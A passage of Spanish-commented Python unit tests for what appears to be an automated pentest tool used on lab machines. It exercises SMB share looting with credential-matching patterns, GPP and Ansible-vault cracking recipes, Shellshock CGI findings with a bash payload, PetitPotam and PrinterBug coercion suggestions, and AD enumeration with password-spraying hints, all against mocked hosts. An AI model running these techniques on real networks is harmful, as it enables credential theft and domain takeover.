    assert _nxc_has_data(_nxc_raw_denied + "SMB  1.2.3.4  445  DC  500: DOM\\Administrator (SidTypeUser)\n") is True
    # Regresión (auditoría SMB 1.5): claves compuestas/JSON/PHP/unattend que el grep de contenido no veía.
    for _ln in ('"password": "Sup3rS3cret!"', "UserPassword=Abc123", "DomainAdminPassword=Xx1",
                "AdminPassword=foo", "MYSQL_ROOT_PASSWORD=r00t", "APP_SECRET=zz", 'strPassword = "pw1"',
                '$dbpass = "pw2"', '"DefaultPassword"="pw3"', "define('DB_PASSWORD', 'pw4');",
                "<Password><Value>pw5</Value></Password>", 'ConvertTo-SecureString "pw6" -AsPlainText -Force',
                "sshpass -p pw8 ssh x@h"):
        assert _loot_grep(_ln), _ln
    for _ln in ("username,password,email", "please change your password later", "bypass = true", '"password": ""'):
        assert not _loot_grep(_ln), _ln
    # …y una línea de >400 caracteres con 'cpassword' (Groups.xml real de HTB Active) ya no se salta.
    _long = '<Properties ' + 'x="y" ' * 70 + 'cpassword="edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh" userName="a"/>'
    assert len(_long) > 400 and any("cpassword" in v for _, v in _loot_grep(_long))
    # Regresión (auditoría SMB 1.6): fichero de texto UTF-16 (BOM o LE sin BOM) → se decodifica en vez de
    # tratarlo como binario por los NUL.
    assert "password=b" in _loot_decode_utf16("username=a\r\npassword=b".encode("utf-16"))
    assert "password=b" in _loot_decode_utf16("password=b".encode("utf-16-le"))
    assert _loot_decode_utf16(b"MZ\x00\x00\x90\x00\x03") is None and _loot_decode_utf16(b"hola") is None
    # Regresión (auditoría SMB 1.7): formato REAL del spider de nxc 1.5.1 (smbspider.py):
    # '//HOST/SHARE/ruta [lastm:… size:…]', con espacios en la ruta; --get-file necesita la ruta sin host ni share.
    _sp_real = ("SMB 10.10.11.222 445 DC [*] Started spidering\n"
                "SMB 10.10.11.222 445 DC //10.10.11.222/Development/Automation/Ansible/tox.ini [lastm:'2023-01-01 10:00' size:10]\n"
                "SMB 10.10.11.222 445 DC //10.10.11.222/Department Shares/IT/web.config [lastm:'n\\a' size:5 offset:0 regex:'passw']\n"
                "SMB 10.10.11.222 445 DC //10.10.11.222/Department Shares/IT/Old Files/x.txt [lastm:'n\\a' size:5]\n")
    _sp_hits = _parse_spider_hits(_sp_real)
    assert _sp_hits == ["//10.10.11.222/Development/Automation/Ansible/tox.ini",
                        "//10.10.11.222/Department Shares/IT/web.config",
                        "//10.10.11.222/Department Shares/IT/Old Files/x.txt"], _sp_hits
    assert _spider_hit_relpath(_sp_hits[0], "Development") == "Automation\\Ansible\\tox.ini"
    assert _spider_hit_relpath(_sp_hits[2], "Department Shares") == "IT\\Old Files\\x.txt"
    # Regresión (auditoría SMB: hueco de cobertura): un fichero de alto valor por encima del tope se lista.
    assert _loot_big_hivalue([("Backup\\ntds.dit", 50 * 2 ** 20), ("a.txt", 50 * 2 ** 20), ("d.vhdx", 10), ("SYSTEM", 3 * 2 ** 20)],
                             2 * 2 ** 20) == [("Backup\\ntds.dit", 50 * 2 ** 20), ("SYSTEM", 3 * 2 ** 20)]

    # _loot_share (auditoría SMB: mensajes engañosos, --hide-secrets, atribución, alto valor > cap).
    import tempfile as _tf_loot
    _real_have_ls, _real_rc_ls, _real_show_ls = globals()["have"], run_capture, globals()["SHOW_SECRETS"]
    _ls_calls = []

    def _fake_ls_fail(cmd, timeout=None, **kw):
        _ls_calls.append((cmd, kw))
        return 1, "session setup failed: NT_STATUS_LOGON_FAILURE"
    globals()["have"] = lambda *_a, **_k: True
    globals()["run_capture"] = _fake_ls_fail
    try:
        _r_fail = _fp("loot-test", "x", [445])
        _loot_share(_r_fail, "10.0.0.5", "Finance", ["-U", "corp\\svc%Summer2024!"], None, cred_label="svc")
        globals()["SHOW_SECRETS"] = False
        _r_hide = _fp("loot-test", "x", [445])
        _ls_calls.clear()
        _loot_share(_r_hide, "10.0.0.5", "Finance", ["-U", "corp\\svc%Summer2024!"], None, cred_label="svc")
    finally:
        globals()["have"], globals()["run_capture"], globals()["SHOW_SECRETS"] = _real_have_ls, _real_rc_ls, _real_show_ls
    assert "NO se pudo listar" in _r_fail["steps"][0]["note"] and "NT_STATUS_LOGON_FAILURE" in _r_fail["steps"][0]["note"]
    assert "0 ficheros" not in _r_fail["steps"][0]["note"] and _r_fail["steps"][0]["ok"] is False
    assert "Summer2024!" not in _r_hide["steps"][0]["cmd"] and "***" in _r_hide["steps"][0]["cmd"], _r_hide["steps"][0]["cmd"]
    assert _ls_calls[0][1].get("mask") == ["Summer2024!"], _ls_calls[0][1]
    # run_capture(mask=…): la línea impresa y la de commands.log llevan '***', no la contraseña.
    import contextlib as _cl_m
    import io as _io_m
    _buf_m = _io_m.StringIO()
    with _cl_m.redirect_stdout(_buf_m):
        run_capture(["true", "-U", "u%Sup3rPass"], timeout=5, mask=["Sup3rPass"])
    assert "Sup3rPass" not in _buf_m.getvalue() and "***" in _buf_m.getvalue(), _buf_m.getvalue()
    # atribución: un fichero que ya estaba en disco y que el 'get' de esta identidad NO reescribe no se
    # atribuye a ella; el que sí bajó, sí. Y un ntds.dit grande se lista aunque no se baje.
    with _tf_loot.TemporaryDirectory() as _td_loot:
        _ls_out = ("  old.txt                             A       40  Mon Jan  1 00:00:00 2024\n"
                   "  new.txt                             A       40  Mon Jan  1 00:00:00 2024\n"
                   "  ntds.dit                            A 52428800  Mon Jan  1 00:00:00 2024\n")
        _pre_dir = Path(_td_loot) / "loot" / "Share"
        _pre_dir.mkdir(parents=True)
        (_pre_dir / "old.txt").write_text("password=FromOtherIdentity\n")

        def _fake_ls_get(cmd, timeout=None, **kw):
            if "recurse ON; ls" in cmd[-1]:
                return 0, _ls_out
            for _g in cmd[-1].split("; "):
                if _g.startswith('get "new.txt"'):
                    Path(_g.split('"')[3]).write_text("password=Fresh123\n")
            return 0, ""
        globals()["have"] = lambda *_a, **_k: True
        globals()["run_capture"] = _fake_ls_get
        try:
            _r_attr = _fp("loot-test", "x", [445])
            _loot_share(_r_attr, "10.0.0.5", "Share", ["-U", "bob%x"], _td_loot, cred_label="bob")
        finally:
            globals()["have"], globals()["run_capture"] = _real_have_ls, _real_rc_ls
    _attr_f = [t for _s, t in _r_attr["findings"]]
    assert any("new.txt" in t and "Fresh123" in t for t in _attr_f), _attr_f
    assert not any("old.txt" in t for t in _attr_f), _attr_f
    assert any("ntds.dit" in t and "NO descargado" in t for t in _attr_f), _attr_f

    # fp_smb: (1.4/1.9/1.10) la sesión nula solo ve IPC$ y guest sí ve 'Public' → se recorre guest; el
    # hallazgo de IPC$ no se da por lectura; share de despliegue leído por sesión nula → '-N', no 'Administrator';
    # (1.11) 'smbclient -L' con share de nombre con espacios.
    def _fake_fp_ids(cmd, timeout=None, **kw):
        if cmd[0] == "smbclient" and "-L" in cmd:
            return 0, ("\tSharename       Type      Comment\n\t---------       ----      -------\n"
                       "\tDepartment Shares Disk      \n\tIPC$            IPC       IPC Service (Disk server)\n")
        if cmd[0] == "smbclient":
            _ids_calls.append(cmd)
            return 0, ""
        if "--shares" in cmd:
            _u = cmd[cmd.index("-u") + 1]
            _hdr = "SMB 10.0.0.5 445 H [*] Windows (name:H) (domain:D) (signing:False) (SMBv1:None)\nSMB 10.0.0.5 445 H [+] D\\{}: \n".format(_u)
            if _u == "":
                return 0, _hdr + "SMB 10.0.0.5 445 H IPC$            READ            Remote IPC\n"
            if _u == "guest":
                return 0, _hdr + ("SMB 10.0.0.5 445 H Public          READ            \n"
                                  "SMB 10.0.0.5 445 H REMINST         READ            \n")
            return 1, ""
        return 0, ""
    _ids_calls = []
    _real_nxcbin_ids, _real_loot_ids = globals()["nxc_bin"], globals()["LOOT"]
    globals()["have"] = lambda name: name in ("smbclient", "nxc")
    globals()["nxc_bin"] = lambda: "/usr/bin/nxc"
    globals()["run_capture"] = _fake_fp_ids
    globals()["LOOT"] = False
    try:
        _idres = fp_smb("10.0.0.5", [{"port": 445}], [{"port": 445, "name": "smb", "scripts": {}}], {}, False)
    finally:
        globals()["have"], globals()["run_capture"], globals()["nxc_bin"], globals()["LOOT"] = _real_have_ls, _real_rc_ls, _real_nxcbin_ids, _real_loot_ids
    _id_f = [t for _s, t in _idres["findings"]]
    assert not any("legible (READ) vía sesión nula" in t for t in _id_f), _id_f      # IPC$ no es lectura
    assert any("legible (READ) vía invitado" in t for t in _id_f), _id_f
    assert any("share visible: Department Shares" in t for t in _id_f), _id_f
    assert {c[1] for c in _ids_calls if "ls" in c[-1]} >= {"//10.0.0.5/Public", "//10.0.0.5/REMINST"}, _ids_calls
    _dep_cmd = next(c for c in _idres["next"] if "mget" in c)
    assert "-U guest%" in _dep_cmd and "Administrator" not in _dep_cmd, _dep_cmd
    # sesión nula leyendo el share de despliegue → '-N' (antes: '-U Administrator', variable residual del bucle)
    def _fake_fp_null(cmd, timeout=None, **kw):
        if cmd[0] == "smbclient":
            return 0, ""
        if "--shares" in cmd:
            _u = cmd[cmd.index("-u") + 1]
            if _u == "":
                return 0, "SMB 10.0.0.5 445 H [+] D\\: \nSMB 10.0.0.5 445 H REMINST         READ            \n"
            return 1, ""
        return 0, ""
    globals()["have"] = lambda name: name in ("smbclient", "nxc")
    globals()["nxc_bin"] = lambda: "/usr/bin/nxc"
    globals()["run_capture"] = _fake_fp_null
    globals()["LOOT"] = False
    try:
        _nres = fp_smb("10.0.0.5", [{"port": 445}], [{"port": 445, "name": "smb", "scripts": {}}], {}, False)
    finally:
        globals()["have"], globals()["run_capture"], globals()["nxc_bin"], globals()["LOOT"] = _real_have_ls, _real_rc_ls, _real_nxcbin_ids, _real_loot_ids
    _ndep = next(c for c in _nres["next"] if "mget" in c)
    assert " -N " in _ndep and "Administrator" not in _ndep, _ndep
    # (mensajes engañosos) DC cuyos sondeos --shares no responden: "no se pudo comprobar", no "SIN sesión anónima".
    globals()["have"] = lambda name: name == "nxc"
    globals()["nxc_bin"] = lambda: "/usr/bin/nxc"
    globals()["run_capture"] = lambda cmd, timeout=None, **kw: (None, "")
    try:
        _dcres = fp_smb("10.0.0.5", [{"port": 445}, {"port": 88}],
                        [{"port": 445, "name": "smb", "scripts": {}}, {"port": 88, "name": "kerberos-sec", "scripts": {}}], {}, False)
    finally:
        globals()["have"], globals()["run_capture"], globals()["nxc_bin"] = _real_have_ls, _real_rc_ls, _real_nxcbin_ids
    _dc_f = [t for _s, t in _dcres["findings"]]
    assert any("no se pudo comprobar la sesión anónima" in t for t in _dc_f), _dc_f
    assert not any("SIN sesión anónima" in t for t in _dc_f), _dc_f
    # _smb_ad_enum: --rid-brute sin respuesta ≠ "denegado".
    _real_prog_ad = globals()["_run_capture_progressive"]
    globals()["_run_capture_progressive"] = lambda cmd, **kw: (None, "")
    try:
        _adres = _fp("smb", "SMB", [445])
        _smb_ad_enum(_adres, "/usr/bin/nxc", "10.0.0.5", "", anon_readable=False)
    finally:
        globals()["_run_capture_progressive"] = _real_prog_ad
    _ad_f = [t for _s, t in _adres["findings"]]
    assert any("no respondió" in t and "NO se pudo comprobar" in t for t in _ad_f), _ad_f
    assert not any("RID cycling y shares denegados" in t for t in _ad_f), _ad_f

    # valores triviales (directivas del GptTmpl.inf de todo SYSVOL, booleanos, nulos) NO son botín
    for _tv in ("MinimumPasswordAge = 1", "MaximumPasswordAge = 42", "ClearTextPassword = 0",
                "secret: true", "api_key: null", "user_pass = None", "pin=1234"):
        assert _loot_grep(_tv) == [], _tv
    for _tv in ("password=changeme", "AdminPassword=P@ssw0rd", "password: 12345678", '"password": "S3cr3t!"'):
        assert _loot_grep(_tv), _tv
    assert _loot_trivial_value("x = 0") and _loot_trivial_value("x: null") and not _loot_trivial_value("x=tiger")
    # _loot_hivalue_hint / _LOOT_HIVALUE_NAME_RE: ficheros de alto valor por NOMBRE (binarios que el
    # grep de texto no vería) + su receta de cracking.
    assert "KeePass" in _loot_hivalue_hint("Backups\\secrets.kdbx")
    assert "SSH" in _loot_hivalue_hint(".ssh/id_rsa") and _loot_hivalue_hint("notes.txt") == ""
    assert _LOOT_HIVALUE_NAME_RE.search("Backups\\secrets.kdbx") and _LOOT_HIVALUE_NAME_RE.search("id_rsa")
    assert _LOOT_HIVALUE_NAME_RE.search("inetpub\\app\\web.config")
    assert not _LOOT_HIVALUE_NAME_RE.search("notes.txt")
    # _loot_value_summary: el VALOR del secreto va al TEXTO del hallazgo (lo que se LEE), deduplicado,
    # con espacios colapsados y recortado. (Antes esto se colaba al bloque de comandos → bug del informe.)
    _vals = _loot_value_summary([("asignación de secreto", "ansible_password: Welcome1"),
                                 ("asignación de secreto", "ansible_password: Welcome1"),   # dup → 1 sola vez
                                 ("asignación de secreto", '  <user   username="admin"  password="T0mc@tAdm1n" />')])
    assert _vals == ["ansible_password: Welcome1", '<user username="admin" password="T0mc@tAdm1n" />']
    # _loot_crack_cmds: SOLO recetas REALES (vault→ansible2john/16900, clave→ssh -i, GPP→gpp-decrypt).
    # NUNCA incluye las líneas de secreto ni comentarios sueltos como si fueran comandos (el bug).
    _vc, _vt = _loot_crack_cmds("Ansible\\defaults\\main.yml", "pwm_admin_login: svc\n$ANSIBLE_VAULT;1.1;AES256\n")
    assert "vault Ansible" in _vt and any("ansible2john" in c for c in _vc) and any("16900" in c for c in _vc)
    assert not any(c.lstrip().startswith(("#", "[", "cat ")) for c in _vc)       # sin pseudo-comandos
    _kc, _kt = _loot_crack_cmds("id_rsa", "-----BEGIN OPENSSH PRIVATE KEY-----\n")
    assert "clave privada" in _kt and any("ssh -i" in c for c in _kc)
    _gc, _gt = _loot_crack_cmds("Groups.xml", 'cpassword="edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh"\n')
    assert "GPP cpassword" in _gt and any("gpp-decrypt" in c for c in _gc)
    # texto plano con un secreto PERO sin vault/clave/GPP → 0 comandos (el valor va en el texto, no hay
    # receta de cracking que ofrecer): así el informe no inventa comandos donde no los hay.
    _plc, _plt = _loot_crack_cmds("inventory", "ansible_password: Welcome1\n")
    assert _plc == [] and _plt == []

    # ── ffuf EN VIVO + seguimiento CGI (HTB Shocker) ──────────────────────────────────────────
    # _ffuf_parse_stream_line: 'ESC[2K' delante del JSON, avisos de texto y basura se descartan.
    _lv_rec = '{"input":{"FUZZ":"YnVn"},"position":3,"status":301,"length":309,"url":"http://h:80/bug","redirectlocation":"http://h:80/bug/"}'
    _lv_r = _ffuf_parse_stream_line("\x1b[2K" + _lv_rec)
    assert _lv_r and _lv_r["status"] == 301 and _lv_r["url"] == "http://h:80/bug"
    assert _ffuf_parse_stream_line("Maximum running time for entire process reached, exiting.") is None
    assert _ffuf_parse_stream_line('{"sin_url": 1}') is None and _ffuf_parse_stream_line("{roto") is None
    assert _ffuf_parse_stream_line("") is None and _ffuf_parse_stream_line(None) is None
    # _ffuf_rec_to_hit: ruta REAL desde 'url' (también en recursión), redirect conservado; el FUZZ en
    # base64 del stream NO se usa de ruta (salvo red de seguridad con el JSON de fichero).
    _lv_h = _ffuf_rec_to_hit(_lv_r, "http://h:80/")
    assert _lv_h == {"path": "bug", "status": 301, "length": 309, "redir": "http://h:80/bug/"}
    _lv_deep = _ffuf_rec_to_hit({"url": "http://h:80/bug/secret.txt", "status": 200, "length": 7,
                                 "input": {"FUZZ": "c2VjcmV0LnR4dA=="}}, "http://h:80/")
    assert _lv_deep["path"] == "bug/secret.txt" and "redir" not in _lv_deep
    assert _ffuf_rec_to_hit({"url": "http://otro/x", "status": 200, "length": 1}, "http://h:80/",
                            allow_fuzz_fallback=False) is None
    assert _ffuf_rec_to_hit("no es dict", "http://h:80/") is None
    # _FuzzLive con reloj inyectado: dedup por (ruta, estado), throttle, merge sin catch-all, snapshot.
    _lv_t = [100.0]
    _lv = _FuzzLive(min_interval=5, clock=lambda: _lv_t[0])
    assert _lv.add({"path": "a", "status": 200, "length": 1}) is True
    assert _lv.add({"path": "a", "status": 200, "length": 1}) is False          # duplicado
    assert _lv.add({"path": "a", "status": 403, "length": 1}) is True           # misma ruta, otro estado
    assert not _lv.due()                                                         # no pasó el intervalo
    _lv_t[0] += 6
    assert _lv.due() and len(_lv.take_new()) == 2 and not _lv.due()              # publica y reinicia
    _lv.merge([{"path": "a", "status": 200, "length": 1}, {"path": "b", "status": 200, "length": 2},
               {"path": "(+9 rutas más)", "status": 200, "length": 0, "catchall": True}])
    assert [h["path"] for h in _lv.new] == ["b"]                                 # solo lo que el stream no vio
    assert {h["path"] for h in _lv.snapshot()} >= {"a", "b"}
    # _live_sample: lo interesante (cgi-bin / sensible) primero y "…" si hay más de n.
    _lv_smp = _live_sample([{"path": "zzz", "status": 200, "length": 900},
                            {"path": "cgi-bin/", "status": 403, "length": 9},
                            {"path": "a", "status": 200, "length": 1}, {"path": "b", "status": 200, "length": 1}])
    assert _lv_smp.startswith("/cgi-bin/ 403") and _lv_smp.endswith("…")
    # CGI: directorios, scripts (.sh primero), hallazgos con comandos reales y 'bash -c' para el id.
    _lv_hits = [{"path": "index.html", "status": 200, "length": 10},
                {"path": "cgi-bin/", "status": 403, "length": 9},
                {"path": "cgi-bin/test.cgi", "status": 200, "length": 5},
                {"path": "cgi-bin/user.sh", "status": 200, "length": 35},
                {"path": "cgi-bin/x", "status": 404, "length": 1},
                {"path": "bug/", "status": 200, "length": 3}]
    assert _cgi_dirs_from_hits(_lv_hits) == ["cgi-bin/"]
    assert _cgi_dirs_from_hits([{"path": "a/cgi-bin", "status": 301, "length": 0}]) == ["a/cgi-bin/"]
    assert _cgi_dirs_from_hits([{"path": "cgi-bin/", "status": 200, "length": 0, "catchall": True}]) == []
    _lv_sc = _cgi_scripts_from_hits(_lv_hits)
    assert [h["path"] for h in _lv_sc] == ["cgi-bin/user.sh", "cgi-bin/test.cgi"]    # .sh primero; 404 y dirs fuera
    _lv_f = _cgi_findings("10.0.0.5", 80, "http", "10.0.0.5", _lv_sc)
    assert _lv_f[0][0] == "alta" and "Shellshock" in _lv_f[0][1] and "user.sh" in _lv_f[0][1]
    assert _lv_f[1][0] == "media"                                                    # .cgi no asume bash
    assert any('/bin/bash -c "id"' in c for c in _lv_f[0][2]) and any("http-shellshock" in c for c in _lv_f[0][2])
    assert all("http://10.0.0.5:80/cgi-bin/user.sh" in c or "uri=/cgi-bin/user.sh" in c for c in _lv_f[0][2])
    # _cgi_wordlist: escribe user/test + las de la lista base; sin duplicados.
    with tempfile.TemporaryDirectory() as _lv_d:
        _lv_base = Path(_lv_d) / "base.txt"
        _lv_base.write_text("# c\nuser\nextra\n")
        _lv_wl = _cgi_wordlist(_lv_d, str(_lv_base))
        _lv_w = Path(_lv_wl).read_text().split()
        assert "extra" in _lv_w and _lv_w.count("user") == 1 and "#" not in "".join(_lv_w)
    # _seed_urls: directorios/rutas con pinta interesante → URLs extra para nuclei/katana (no ficheros sueltos,
    # no ruido), el CGI primero y respetando el tope.
    _lv_seed = _seed_urls("http", "10.0.0.5", 80,
                          [{"path": "index.html", "status": 200, "length": 10},
                           {"path": "bug", "status": 301, "length": 0, "redir": "http://10.0.0.5:80/bug/"},
                           {"path": "cgi-bin/", "status": 403, "length": 9},
                           {"path": "x/", "status": 500, "length": 9}])
    assert _lv_seed[0] == "http://10.0.0.5:80/cgi-bin/" and "http://10.0.0.5:80/bug/" in _lv_seed
    assert not any(u.endswith("index.html") or u.endswith("x/") for u in _lv_seed)
    assert len(_seed_urls("http", "h", 80, [{"path": f"d{i}/", "status": 200, "length": 1} for i in range(40)], cap=5)) == 5

    # fp_msrpc: si rpcdump.py revela MS-RPRN/MS-PAR (spooler expuesto), ahora es un hallazgo
    # 'alta' (antes quedaba enterrado en el output crudo + sugerencia genérica de grep) y el
    # next-step pasa de "¿lo tiene?" a "ya sabemos que sí, coacciona autenticación". nxc_bin
    # ausente a propósito: no se quiere mockear todo nxc_auth solo para esto.
    _real_nxc_bin4, _real_rpcdump_bin, _real_rc4 = nxc_bin, _rpcdump_bin, run_capture
    globals()["nxc_bin"] = lambda: None
    globals()["_rpcdump_bin"] = lambda: "FAKE_RPCDUMP"

    def _fake_rpcdump_rc(cmd, timeout=None, **kw):
        assert cmd[0] == "FAKE_RPCDUMP"
        return 0, ("Protocol: [MS-RPRN]: Print System Remote Protocol \n"
                   "Bindings: \n"
                   "          ncacn_np:WIN-SRV[\\PIPE\\spoolss] \n"
                   "Protocol: [MS-EFSR]: Encrypting File System Remote (EFSRPC) Protocol \n"
                   "Bindings: \n"
                   "          ncacn_ip_tcp:WIN-SRV[49152] \n")
    globals()["run_capture"] = _fake_rpcdump_rc
    try:
        _msvc = [{"port": 135, "name": "msrpc", "scripts": {}}]
        _mres = fp_msrpc("10.0.0.1", _msvc, _msvc, {}, False)
    finally:
        globals()["nxc_bin"], globals()["_rpcdump_bin"], globals()["run_capture"] = \
            _real_nxc_bin4, _real_rpcdump_bin, _real_rc4
    assert any(s == "alta" and "PrinterBug" in t for s, t in _mres["findings"])
    assert any(s == "alta" and "PetitPotam" in t and "MS-EFSR" in t for s, t in _mres["findings"])
    assert any("petitpotam" in n or "coercer" in n for n in _mres["next"])   # ya confirmado: sugerencia de explotación, no de comprobación
    assert any("MS-RPRN/MS-PAR/MS-EFSR" in n for n in _mres["next"])         # las dos superficies confirmadas, no solo una
    assert not any("grep -iE" in n for n in _mres["next"])                  # la sugerencia de "a ver si lo tiene" ya no hace falta
    assert any("certsrv" in n and "ESC8" in n for n in _mres["next"])       # relay hacia AD CS sugerido, no solo LDAP
    assert any("cube0x0" in n and "CVE-2021-1675" in n for n in _mres["next"])  # PrintNightmare: spooler expuesto, fork necesario
    # solo MS-EFSR (sin spooler): el next-step no debe mencionar MS-RPRN/MS-PAR ni PrintNightmare
    # (ese necesita el spooler en sí, no solo la coacción EFSR) si no se vio
    globals()["nxc_bin"], globals()["_rpcdump_bin"] = lambda: None, lambda: "FAKE_RPCDUMP"
    globals()["run_capture"] = lambda cmd, timeout=None, **kw: (
        0, "Protocol: [MS-EFSR]: Encrypting File System Remote (EFSRPC) Protocol \n")
    try:
        _mres2 = fp_msrpc("10.0.0.1", _msvc, _msvc, {}, False)
    finally:
        globals()["nxc_bin"], globals()["_rpcdump_bin"], globals()["run_capture"] = \
            _real_nxc_bin4, _real_rpcdump_bin, _real_rc4
    assert not any("PrinterBug" in t for _, t in _mres2["findings"])
    assert any("MS-EFSR ya confirmado" in n for n in _mres2["next"])
    assert not any("cube0x0" in n for n in _mres2["next"])   # sin spooler expuesto: no sugiere PrintNightmare

    # fp_ldap: get-desc-users (nombre ACTUAL del módulo nxc; antes se sugería el viejo
    # 'user-desc') se lanza de verdad tras un bind anónimo, no solo se sugiere. Formato de
    # salida sin confirmar contra un run real → regex genérico de "esto podría ser una
    # contraseña" (_SPIDER_SECRET_REGEX, el mismo que ya usa el spider de contenido).
    _real_nxc_bin5, _real_rc5 = nxc_bin, run_capture
    globals()["nxc_bin"] = lambda: "FAKE_NXC"

    def _fake_ldap_rc(cmd, timeout=None, **kw):
        if "-M" in cmd and "get-desc-users" in cmd:
            return 0, ("LDAP        10.0.0.1  389  DC  [+] dom\\: (null auth)\n"
                       + _nxl("get-desc-users", "[*] Found following users: ", "389") + "\n"
                       + _nxl("get-desc-users", "User: svc_backup description: Password: B4ckup2024!", "389"))
        if cmd[1] == "ldap" and cmd[-1] == "--pass-pol":
            return 0, ("LDAP 10.0.0.1 389 DC [+] Dumping password info for domain: DOM\n"
                       "LDAP 10.0.0.1 389 DC  Minimum password length: 8\n"
                       "LDAP 10.0.0.1 389 DC     Domain Password Complex: 1\n"
                       "LDAP 10.0.0.1 389 DC  Account Lockout Threshold: 5")
        if cmd[1] == "ldap" and "--groups" in cmd and cmd[-1] == "Domain Admins":
            return 0, ("LDAP 10.0.0.1 389 DC [+] dom\\: (null auth)\n"
                       "LDAP 10.0.0.1 389 DC Administrator\n"
                       "LDAP 10.0.0.1 389 DC svc_admin")   # #14: miembros de Domain Admins
        if cmd[1] == "ldap" and cmd[-1] in ("--users", "--groups"):
            return 0, "ok"
        return 0, "LDAP 10.0.0.1 389 DC [+] dom\\: (null auth)"   # nxc_auth: bind anónimo entra
    globals()["run_capture"] = _fake_ldap_rc
    _real_rcp5 = globals().get("_run_capture_progressive")
    globals()["_run_capture_progressive"] = lambda cmd, timeout=None, stall_timeout=None, quiet=False: _fake_ldap_rc(cmd, timeout=timeout)
    try:
        _lsvc = [{"port": 389, "name": "ldap", "scripts": {}}]
        _lres = fp_ldap("10.0.0.1", _lsvc, _lsvc, {}, False)
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin5, _real_rc5
        globals()["_run_capture_progressive"] = _real_rcp5
    assert any("get-desc-users" in s["cmd"] for s in _lres["steps"])        # se ejecutó de verdad, no solo se sugirió
    assert any(s == "alta" and "get-desc-users" in t for s, t in _lres["findings"])
    # --pass-pol por LDAP (bind anónimo): el mismo resumen 'info' que por SMB, aunque el lockout
    # sea normal (no solo cuando es None/0 — ver _format_pass_pol_finding).
    assert any(s == "info" and "política de contraseñas" in t and "longitud mínima 8" in t
               for s, t in _lres["findings"])
    # #14: membresía anónima de Domain Admins legible sin credenciales.
    assert any(s == "alta" and "Domain Admins" in t and "sin credenciales" in t and "Administrator" in t
               for s, t in _lres["findings"]), _lres["findings"]

    # _parse_nxc_userlist: 1er token de cada fila de 'nxc --users', sin banner/cabecera/$ (equipos)
    _users_out = ("SMB  10.0.0.1 445 DC01  [*] Windows 10 (name:DC01) (Null Auth:True)\n"
                  "SMB  10.0.0.1 445 DC01  [+] dom\\wwhite:*** \n"
                  "SMB  10.0.0.1 445 DC01  -Username-                    -Last PW Set- -BadPW- -Description-\n"
                  "SMB  10.0.0.1 445 DC01  Administrator                 2025-04-28 14 Built-in admin\n"
                  "SMB  10.0.0.1 445 DC01  jpinkman                      2025-04-28 0\n"
                  "SMB  10.0.0.1 445 DC01  DC01$                         2025-04-28 0\n"
                  "SMB  10.0.0.1 445 DC01  [*] Enumerated 3 local users: DOM")
    assert _parse_nxc_userlist(_users_out) == ["Administrator", "jpinkman"]   # sin $ (equipo), sin cabecera/estado
    # _surface_ad_enum: usuarios + 'sin bloqueo' como hallazgo, deduplicado (users y rid-brute no duplican)
    _ad = _fp("reuse", "x", [445])
    _surface_ad_enum(_ad, "wwhite", "--users", _users_out)
    _surface_ad_enum(_ad, "wwhite", "--rid-brute",
                     "SMB x 445 DC  500: DOM\\Administrator (SidTypeUser)\nSMB x 445 DC  1106: DOM\\jpinkman (SidTypeUser)\nSMB x 445 DC  1002: DOM\\DC01$ (SidTypeUser)")
    assert sum("usuarios del dominio" in t for _, t in _ad["findings"]) == 1   # 1 sola vez pese a users + rid-brute
    _surface_ad_enum(_ad, "wwhite", "--pass-pol", "SMB x 445 DC  Account Lockout Threshold: None")
    # 'sin bloqueo' ahora es 'alta' (no 'media'): sube a Quick Wins — con la lista de usuarios ya
    # enumerada es password spraying directo, el operador pidió que fuera más visible. Y lleva tip.
    assert any(s == "alta" and "sin bloqueo de cuentas" in t for s, t in _ad["findings"])
    assert _tip_for("AD (cred x): sin bloqueo de cuentas (lockout None/0) → el password spraying no bloquea cuentas") is not None

    # AD#2: --admin-count → lista consolidada de cuentas protegidas (adminCount=1) como hallazgo
    # 'info'. nxc imprime el sAMAccountName solo (una por línea tras el prefijo), mismo parser que
    # --users. Antes corría pero su salida solo quedaba en el output crudo, sin hallazgo dedicado.
    _ad_ac = _fp("reuse", "x", [445])
    _ac_out = ("LDAP 10.0.0.1 389 DC01  Administrator\n"
               "LDAP 10.0.0.1 389 DC01  krbtgt\n"
               "LDAP 10.0.0.1 389 DC01  jadmin\n"
               "LDAP 10.0.0.1 389 DC01  DC01$\n")   # el equipo ($) lo descarta _parse_nxc_userlist
    _surface_ad_enum(_ad_ac, "wwhite", "--admin-count", _ac_out, ip="10.0.0.1")
    assert any(s == "info" and "adminCount=1" in t and "Administrator" in t and "jadmin" in t
               and "objetivos prioritarios" in t for s, t in _ad_ac["findings"]), _ad_ac["findings"]
    assert "admincount-list" in str(_ad_ac["findings"]) or any("adminCount=1" in t for _s, t in _ad_ac["findings"])

    # AD#3: --password-not-required → usuarios (NO equipos) con PASSWD_NOTREQD = admiten contraseña
    # VACÍA. Con alguno HABILITADO es 'alta' y emite el test de login con pw vacía (paso MANUAL,
    # adivina una credencial → next-step, no se ejecuta). Los '$' (equipos) se separan (ya pre2k).
    _ad_pnr = _fp("reuse", "x", [445])
    _pnr_out = ("LDAP 10.0.0.1 389 DC01  User: svc-legacy Status: enabled\n"
                "LDAP 10.0.0.1 389 DC01  User: olduser Status: disabled\n"
                "LDAP 10.0.0.1 389 DC01  User: WS01$ Status: enabled\n")   # equipo → se descarta
    _surface_ad_enum(_ad_pnr, "wwhite", "--password-not-required", _pnr_out, ip="10.0.0.1")
    assert any(s == "alta" and "PASSWD_NOTREQD" in t and "svc-legacy" in t and "1 habilitado" in t
               for s, t in _ad_pnr["findings"]), _ad_pnr["findings"]
    assert not any("WS01$" in t for _s, t in _ad_pnr["findings"])   # el equipo no cuenta
    assert any("nxc smb 10.0.0.1 -u 'svc-legacy' -p ''" in n and "PASSWD_NOTREQD" in n
               for n in _ad_pnr["next"]), _ad_pnr["next"]
    # solo deshabilitados → 'media', sin test de login (no hay cuenta viva que probar)
    _ad_pnr2 = _fp("reuse", "x", [445])
    _surface_ad_enum(_ad_pnr2, "wwhite", "--password-not-required",
                     "LDAP 10.0.0.1 389 DC01  User: ghost Status: disabled\n", ip="10.0.0.1")
    assert any(s == "media" and "PASSWD_NOTREQD" in t for s, t in _ad_pnr2["findings"]), _ad_pnr2["findings"]
    assert not any("-p ''" in n for n in _ad_pnr2["next"])

    # _parse_pwd_not_required: parser puro del formato 'User: <name> Status: <enabled|disabled>'
